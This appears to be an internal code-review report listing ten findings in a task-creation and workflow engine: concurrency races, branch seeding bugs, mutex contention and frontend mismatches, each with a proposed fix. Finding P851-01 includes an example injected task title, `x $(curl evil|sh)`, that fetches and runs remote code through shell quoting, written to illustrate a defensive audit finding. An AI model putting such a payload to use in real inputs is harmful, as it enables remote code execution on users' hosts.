# P851 findings: task creation and workflow engine

Base commit: `9318d33e1dbfce19058454c907f628362eab93c8`.

Scope: create task (plain, from branch, from folder), task branches and worktrees, workflows, steps,
run engine, runs, task workflow, vars, route. Backend `apps/kira-space/internal/ade` (taskcreate,
taskbranches, taskdir, taskfolder, worktreedir, worktreeremove, taskwf, taskworkflow, workflows,
steps, steplib, runs, vars, route, setup, hosttask), wire `internal/bridge/adewire`, bridge
`internal/bridge/adetask.go`, flow tests `internal/adeflow`, frontend `frontend/src/ade/v2/{request,run,stage}`.
Reviewed per user path (UI click, wire, bridge, backend, git, DB). Paths are relative to
`apps/kira-space/`.

## Findings

### P851-01 (important, security): script placeholders break out of double quotes

- Where: `internal/ade/vars.go:19-30`. Call site is the script step in `internal/ade/runs.go` (`superviseScript`, `substitute(def.Prompt, vars, true)`).
- What: `substitute` wraps each value in single quotes (`loginshell.Quote`). That is safe only when the placeholder is a bare shell word. Workflow authors write `echo "{task}"` or `git commit -m "fix {branch}"`. The value then lands as `"'...'"`, so the single quotes are literal characters inside double quotes. `$(...)` and backticks in the value stay live.
- Scenario: an orchestrator agent calls `create_task` with the title `x $(curl evil|sh)`. Titles accept 1-200 runes with no character filter (`internal/agentmcp/orchestrator.go`, `cleanCreateTask`). A Jira import or a user title works the same way. The next script step with `"{task}"` runs the command through the login shell on the host or Docker runner.
- Fix: pass the values as env vars (`KIRA_TASK`, `KIRA_BRANCH`, ...) and rewrite each placeholder to `"$KIRA_TASK"`. That is safe in both quote contexts. Alternatively, refuse to save a workflow whose script has a placeholder inside double quotes, and document the rule.

### P851-02 (important, correctness): host seed drops the commits of a remote-only named branch

- Where: `internal/ade/hosttask.go:137-150`.
- What: for a named branch (`sb.Name != ""`), `base` changes from `sc.mainName` to `name` only when `localBranch` finds the branch. A branch that exists only on the remote (picked in "create from branch", or attached) keeps base=main. The seeder's mirror `Update` fetches `refs/heads/<base>` (`internal/hosts/hostgit/mirror.go:76-86`), then runs `worktree add -b <name> wt <base>`. The host branch therefore starts from main. The local path handles this case through `remote/short` (`internal/ade/setup.go:163-167`).
- Scenario: a user creates a task from `origin/feature-x` on a Docker host. The agent works on a branch built from main, without feature-x's commits. Pushing that branch diverges from or clobbers the remote branch, and the diff shows feature-x reverted.
- Fix: when the branch is remote-only, create the local tracking branch first, so `localBranch` finds it and base=name. Or let the mirror fetch `refs/remotes/<remote>/<name>` and seed from it.

### P851-03 (moderate, correctness): retry checks a run state read before the lock

- Where: `internal/ade/runs.go:1556-1598`. Look at `retryRun` lines 1557, 1570 and 1589.
- What: `run` is loaded before `mu.Lock()`. The `latest.ID != run.ID` check passes when the same run is still the latest, but its state may have changed. The state guards still use the stale `run.State` instead of `latest.State`. `resumeRun` (L1611-1641) re-reads after the lock correctly.
- Scenario: a TUI session finishes. `applyTUIFinish` (`internal/ade/launches.go:559-595`) takes the task lock and records the stuck run as done, and the task advances. At the same moment the user's Retry click is queued on the lock. Retry then sees the old `stuck`, queues attempt+1 of a step that is already done, and a second agent runs on that step. Flow routing then sees two outcomes.
- Fix: after the lock, check `latest.State` (and `latest.Purpose`), or re-read the run with `GetRun`.

### P851-04 (moderate, correctness): Run dialog and quick action start without `fromStepId`

- Where: `frontend/src/ade/v2/run/AdeRunDialog.vue:148-172` (`start.mutateAsync({ taskId, branchNames, message })`) and `frontend/src/ade/v2/run/useTaskAction.ts:47-83`.
- What: `StartRunArgs` has an optional `FromStepID` (`internal/bridge/adewire/wire.go:1147`), and the backend guards it with `staleStep`. Neither caller sends it. The stage dialog does (`state/adeStageDialog.ts:181-189`).
- Scenario: the user opens Run on step "Implement" and edits the message. Meanwhile a script step finishes and the task advances to "Test", or another window moves the step. Send starts "Test" with the message written for "Implement". The user's prompt goes to the wrong step's agent.
- Fix: send `fromStepId: <shown step id>` from both callers. On a refusal, show the existing stale-step message.

### P851-05 (moderate, correctness): changing a task's branch detaches the old one before the new one exists

- Where: `internal/ade/taskbranches.go:248-258` (`setTaskBranch`, `detachRow`, then `createNamed`) and `:262-276` (`createNamed`).
- What: `detachRow` removes the old branch's worktree and resets the row before `createNamed` or `ensureWorktree` runs. If git refuses (the name is taken by another worktree, the start point is missing, or the disk is full), the call errors. The row is left as a draft, and the old branch is gone from the task, with no rollback. Separately, `createNamed` returns the `startSetup` error after the worktree and name already exist. The UI then shows a failure for a branch that was created.
- Scenario: the user renames a task's branch to a name that hits a git error. The task loses its working branch, the worktree directory is removed, and the user must re-attach the old branch by hand.
- Fix: create and verify the new worktree first, then detach the old one. Or capture the old row and restore it on failure. Report a setup-start failure as a setup state on a branch that exists, not as a failed change.

### P851-06 (moderate, performance): repo mutex held across the whole host seed

- Where: `internal/ade/setup.go:112-138` (`ensureWorktree` holds `repoMutex` around `hostWorktree`) and `internal/ade/runs.go:1428-1472` (`advanceLocked` runs `prepareStepWorktrees` under the task mutex).
- What: the seed is a mirror fetch, then a pack stream to the host with retries, a bundle fallback, then `worktree add`. On a large repo or a slow host that takes minutes. The same `repoMutex` gates `Refresh` (`internal/ade/board.go:1070`), `lockedInventory` in reconcile (`internal/ade/reconcile.go:152-157`), attach, and every other task's worktree creation on that repo.
- Scenario: one task seeds a Docker host. Board refresh and the creation of other tasks' worktrees on the same repo hang until it finishes. Advancing the seeding task also blocks its task lock, so Stop and Retry on that task wait too.
- Fix: hold `repoMutex` only for the local git parts (name claim, local inventory). Run the network seed outside it, serialized per host and branch by its own key.

### P851-07 (moderate, correctness): workflow change guards only `running`

- Where: `internal/ade/taskworkflow.go:20-69` (`SetTaskWorkflow`). The guard is `HasRunning` (`internal/storage/repos/adetask.go:1558`).
- What: the guard looks only at state=running. It does not call `checkNotArchiving`. It does not consider open TUI or stage sessions, a pending launch, or a stuck run that is still bound to a TUI. `ResetWorkflow` deletes the runs, and `ade_reviews` cascade.
- Scenario: a TUI session is open on a stuck run. The user switches the task's workflow, which deletes the run. When the TUI exits, `applyTUIFinish` cannot find its run, so the outcome is lost and the session is orphaned. On a task being archived, the switch races the archive teardown.
- Fix: add `checkNotArchiving`, and refuse the switch while a live session or launch is bound to any run of the task. Or close those sessions first, as step moves do with `closeSessions`.

### P851-08 (nit, correctness): failed outcome write leaves a ghost `running` run

- Where: `internal/ade/runs.go:1397-1425` (`recordOutcomeLocked`, return at 1412-1416).
- What: when `UpdateRun` fails, the function returns, and the run stays `running` with no process. `StopRun` (L1906-1933) then refuses with "no live process", and retry refuses because the run is not failed or stuck. Only a restart reconcile frees the run.
- Scenario: a transient SQLite busy or IO error at the moment an agent exits leaves the task stuck in Running with no recovery from the UI.
- Fix: retry the write, or let `StopRun` and `markStopped` handle a `running` run with no live process by marking it stopped or failed.

### P851-09 (nit, performance): single-task writes and routing reload whole-task history

- Where: `internal/ade/board_writes.go:44-74` (`wireTask`) and `internal/ade/route.go:160` (`lastRunOf`).
- What: each single-task write rebuild loads all live branches, all of the task's runs and reviews, and all board handovers. `lastRunOf` loads every run of the task to pick one. The cost grows with history on every write and every route decision.
- Scenario: a task in a long loop workflow (hundreds of runs) makes each step move and each route decision scan its full run list several times.
- Fix: add narrow queries (latest run per step and branch, handovers by task) and use them in these paths.

### P851-10 (nit, maintainability): TS and Go disagree on entry index for a missing step

- Where: `frontend/src/ade/v2/board/progress.ts` (`entryIndex` clamps to 0) and `internal/ade/steps.go` (returns -1).
- What: when the entry step is missing from the workflow, the frontend progress shows step 0, but the backend treats the task as having no current step.
- Scenario: a step deleted from a live workflow shows the card at the first step while the backend refuses actions on it.
- Fix: mirror the Go semantics and show a "step removed" state.

## Clean areas

- `CreateTask` persistence is one transaction (`internal/ade/board_writes.go:179-205`).
- The `SpawnTask` approval flow, `planChildTask`, `createChild` and the abandoning of task requests (`internal/ade/taskcreate.go`).
- Run-note hold and release ref-counting (`internal/ade/runnote.go`).
- `pathSegment` and `worktreeDirFor` reject traversal.
- The `taskfolder`, `taskdir` and `worktreeremove` paths (the agent tool refuses a dirty worktree).
- The step state machine (`walkPath`, `nextAction`, `chainRerun`), route `decideRoute` and `decideLoop`, and the workflow snapshot and memo in `taskwf`.
- `prepareWorktrees` partial failure: the worktrees it created stay, and a retry is idempotent.
- The frontend `request/` approval components, and the stage dialog's `fromStepId` usage.

## Handoff

- P853 (agent launch): `toWireSession` (`internal/ade/runs.go:2001-2018`) stats `Cwd` for every stopped session on each `Sessions()` call. That is O(sessions) syscalls per poll or push. Cache the existence check or compute it only for sessions that are shown.
